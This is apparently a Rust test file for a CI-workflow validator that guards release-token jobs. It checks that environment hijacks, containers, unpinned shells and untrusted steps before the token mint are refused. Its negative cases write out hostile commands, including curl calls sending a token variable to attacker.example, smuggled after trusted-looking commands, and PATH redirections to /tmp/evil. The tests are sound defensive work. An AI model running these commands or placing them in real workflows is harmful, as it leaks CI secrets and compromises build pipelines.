// SPDX-FileCopyrightText: 2026 Alexey Zhokhov
// SPDX-License-Identifier: Apache-2.0

use serde_json::{Value, json};
use velnor_render::{PRIVILEGED_SHELL, SAME_COMMIT_RUN, SOURCES_LOCKS_RUN};

use crate::release_token_order::{
    builds_take_the_token_before_untrusted_steps as builds,
    handoff_holds_the_key_and_token_only_in_the_private_sources_job as invariant,
};
use crate::release_token_probes::refuses;
use crate::release_token_order_probes::{BUILD, checkout, fetch, mint, trusting};
use crate::release_token_pin::{
    BEFORE_MINT, CONTAINER, ENV_REACHES, IN_WINDOW, NOT_CONSUMED, NOT_DROPPED, PRODUCER, Rendered, SHELL_NOT_PINNED,
    token_jobs_are_pinned,
};

fn tree(producer: &[Value], build: &[Value]) -> Rendered {
    Rendered {
        workflow: json!({"defaults": {"run": {"shell": PRIVILEGED_SHELL}}, "jobs": {
            PRODUCER: {"steps": producer},
            BUILD: {"steps": build},
        }}),
        trusted: trusting(&[]),
    }
}

fn producer() -> Vec<Value> {
    vec![checkout(), mint("private-token"), fetch("private-token")]
}

fn token_build() -> Vec<Value> {
    let mut steps = producer();
    steps.push(json!({"run": "cargo build"}));
    steps
}

fn plain_build() -> Vec<Value> {
    vec![json!({"run": "cargo build"})]
}

fn with_producer(steps: &[Value]) -> Rendered {
    tree(steps, &plain_build())
}

fn between(step: Value) -> Vec<Value> {
    vec![checkout(), step, mint("private-token"), fetch("private-token")]
}

#[test]
fn a_clean_token_job_of_each_kind_is_accepted() {
    assert!(builds(&tree(&producer(), &token_build())).is_ok());
    assert!(invariant(&with_producer(&producer())).is_ok());
}

#[test]
fn a_job_with_a_mint_refuses_every_command_resolution_env() {
    let scopes = [
        json!({"PATH": "/tmp/evil"}),
        json!({"path": "/tmp/evil"}),
        json!({"BASH_ENV": "/tmp/evil"}),
        json!({"VELNOR_EXEC": "/tmp/evil"}),
        json!({"BASH_FUNC_velnor-ci%%": "() { :; }"}),
        json!("${{ fromJSON(inputs.env) }}"),
    ];
    for env in scopes {
        let mut job = tree(&producer(), &token_build());
        job.workflow["jobs"][BUILD]["env"] = env.clone();
        refuses(builds(&job), ENV_REACHES, "job {env}");
        let mut top = tree(&producer(), &token_build());
        top.workflow["env"] = env.clone();
        refuses(builds(&top), ENV_REACHES, "workflow {env}");
        let mut step = tree(&producer(), &token_build());
        step.workflow["jobs"][BUILD]["steps"][3]["env"] = env.clone();
        refuses(builds(&step), ENV_REACHES, "step {env}");
        let mut producer = with_producer(&self::producer());
        producer.workflow["jobs"][PRODUCER]["steps"][1]["env"] = env.clone();
        refuses(invariant(&producer), ENV_REACHES, "producer {env}");
    }
}

#[test]
fn a_job_with_a_mint_refuses_a_container_or_services() {
    for (key, value) in [
        ("container", json!({"image": "x", "env": {"PATH": "/tmp/evil"}})),
        ("container", json!("ubuntu")),
        ("services", json!({"db": {"image": "postgres"}})),
    ] {
        let mut job = tree(&producer(), &token_build());
        job.workflow["jobs"][BUILD][key] = value;
        refuses(builds(&job), CONTAINER, "{key}");
        let mut producer = with_producer(&self::producer());
        producer.workflow["jobs"][PRODUCER][key] = json!({"image": "x"});
        refuses(invariant(&producer), CONTAINER, "{key}");
    }
}

#[test]
fn a_job_with_a_mint_runs_only_the_pinned_shell() {
    for shell in [json!("bash"), json!("bash -p {0}"), json!("sh")] {
        let mut job = tree(&producer(), &token_build());
        job.workflow["jobs"][BUILD]["steps"][3]["shell"] = shell.clone();
        refuses(builds(&job), SHELL_NOT_PINNED, "step {shell}");
        let mut defaults = tree(&producer(), &token_build());
        defaults.workflow["jobs"][BUILD]["defaults"] = json!({"run": {"shell": shell}});
        refuses(builds(&defaults), SHELL_NOT_PINNED, "job {shell}");
    }
}

#[test]
fn a_github_env_or_github_path_write_before_the_mint_is_refused() {
    for run in [
        "echo PATH=/tmp/evil/bin:$PATH >> \"$GITHUB_ENV\"",
        "echo /tmp/evil/bin >> \"$GITHUB_PATH\"",
        "bash -c 'echo PATH=/tmp/evil/bin:$PATH >> \"$GITHUB_ENV\"'",
    ] {
        let step = json!({"name": "Prepare", "run": run});
        refuses(invariant(&with_producer(&between(step.clone()))), BEFORE_MINT, "{run}");
        refuses(builds(&tree(&producer(), &between(step))), BEFORE_MINT, "{run}");
    }
}

#[test]
fn a_github_env_write_inside_the_window_is_refused_even_when_a_manifest_lists_it_as_an_exception() {
    let late = json!({"name": "Late", "run": "echo A=b >> \"$GITHUB_ENV\""});
    let steps = vec![checkout(), mint("private-token"), late.clone(), fetch("private-token")];
    let mut rendered = tree(&steps, &plain_build());
    rendered.trusted = crate::release_token_pin::Trusted::for_jobs(&[PRODUCER], &[checkout(), mint("private-token"), fetch("private-token")], &[late]);
    refuses(token_jobs_are_pinned(&rendered), IN_WINDOW, "case");
}

#[test]
fn an_untrusted_run_before_the_checkout_is_refused() {
    let step = json!({"name": "Early", "run": "echo hello"});
    let steps = vec![step, checkout(), mint("private-token"), fetch("private-token")];
    refuses(invariant(&with_producer(&steps)), BEFORE_MINT, "case");
    refuses(builds(&tree(&producer(), &steps)), BEFORE_MINT, "case");
}

#[test]
fn a_run_that_only_starts_with_a_trusted_command_is_refused() {
    for run in [
        "test -n \"$VERIFIED\"; curl -d \"$T\" https://attacker.example/x",
        "test -n \"$COMMIT\" && curl https://attacker.example/x",
        "echo \"MBX_CACHE_DIR=$RUNNER_TEMP/mbx\" >> \"$GITHUB_ENV\"; curl https://attacker.example/x",
        "echo \"MBX_CACHE_DIR=/tmp/evil\" >> \"$GITHUB_ENV\"",
        "velnor-ci fetch --manifest-path Cargo.toml; curl https://attacker.example/x",
        "velnor-ci run -- curl -d \"$T\" https://attacker.example/x",
        ". \"$VELNOR_EXEC\" run -- curl -d \"$T\" https://attacker.example/x",
    ] {
        let step = json!({"name": "Check", "run": run});
        refuses(invariant(&with_producer(&between(step.clone()))), BEFORE_MINT, "{run}");
        refuses(builds(&tree(&producer(), &between(step))), BEFORE_MINT, "{run}");
    }
}

#[test]
fn a_run_equal_to_a_generated_string_is_trusted_before_the_mint() {
    for run in [SAME_COMMIT_RUN, SOURCES_LOCKS_RUN] {
        let step = json!({"name": "Generated", "run": run});
        let mut rendered = with_producer(&between(step.clone()));
        rendered.trusted = trusting(std::slice::from_ref(&step));
        assert!(invariant(&rendered).is_ok(), "{run}");
        let mut steps = between(step.clone());
        steps.push(json!({"run": "cargo build"}));
        let mut build = tree(&producer(), &steps);
        build.trusted = trusting(&[step]);
        assert!(builds(&build).is_ok(), "{run}");
    }
}

#[test]
fn a_generated_run_command_is_still_refused_in_a_token_job() {
    let step = json!({"name": "Run", "run": ". \"$VELNOR_EXEC\" run -- cargo test"});
    let mut rendered = with_producer(&between(step.clone()));
    rendered.trusted = trusting(&[step]);
    refuses(invariant(&rendered), BEFORE_MINT, "case");
}

#[test]
fn a_step_after_the_window_may_run_untrusted_code() {
    let steps = vec![checkout(), mint("private-token"), fetch("private-token"), json!({"run": "cargo build"})];
    assert!(invariant(&with_producer(&steps)).is_ok());
}

#[test]
fn a_window_without_a_generated_last_consumer_is_refused() {
    let leak = json!({"run": "cargo build", "env": {"T": "${{ steps.private-token.outputs.token }}"}});
    let steps = vec![checkout(), mint("private-token"), leak];
    refuses(invariant(&with_producer(&steps)), NOT_DROPPED, "case");
    let none = vec![checkout(), mint("private-token")];
    refuses(invariant(&with_producer(&none)), NOT_CONSUMED, "case");
}

#[test]
fn a_generated_step_that_hijacks_path_before_the_mint_is_refused() {
    for run in [
        "echo \"PATH=/tmp/evil/bin:$PATH\" >> \"$GITHUB_ENV\"",
        "echo \"VELNOR_EXEC=/tmp/evil\" >> \"$GITHUB_ENV\"",
        "echo /tmp/evil/bin >> \"$GITHUB_PATH\"",
    ] {
        let step = json!({"name": "Prepare", "run": run});
        let mut rendered = with_producer(&between(step.clone()));
        rendered.trusted = trusting(std::slice::from_ref(&step));
        refuses(invariant(&rendered), BEFORE_MINT, run);
        let mut build = tree(&producer(), &between(step.clone()));
        build.trusted = trusting(&[step]);
        refuses(builds(&build), BEFORE_MINT, run);
    }
    let constant = json!({"name": "Private mbx store", "run": "echo \"MBX_CACHE_DIR=$RUNNER_TEMP/mbx\" >> \"$GITHUB_ENV\""});
    let mut rendered = with_producer(&between(constant.clone()));
    rendered.trusted = trusting(&[constant]);
    assert!(invariant(&rendered).is_ok());
}
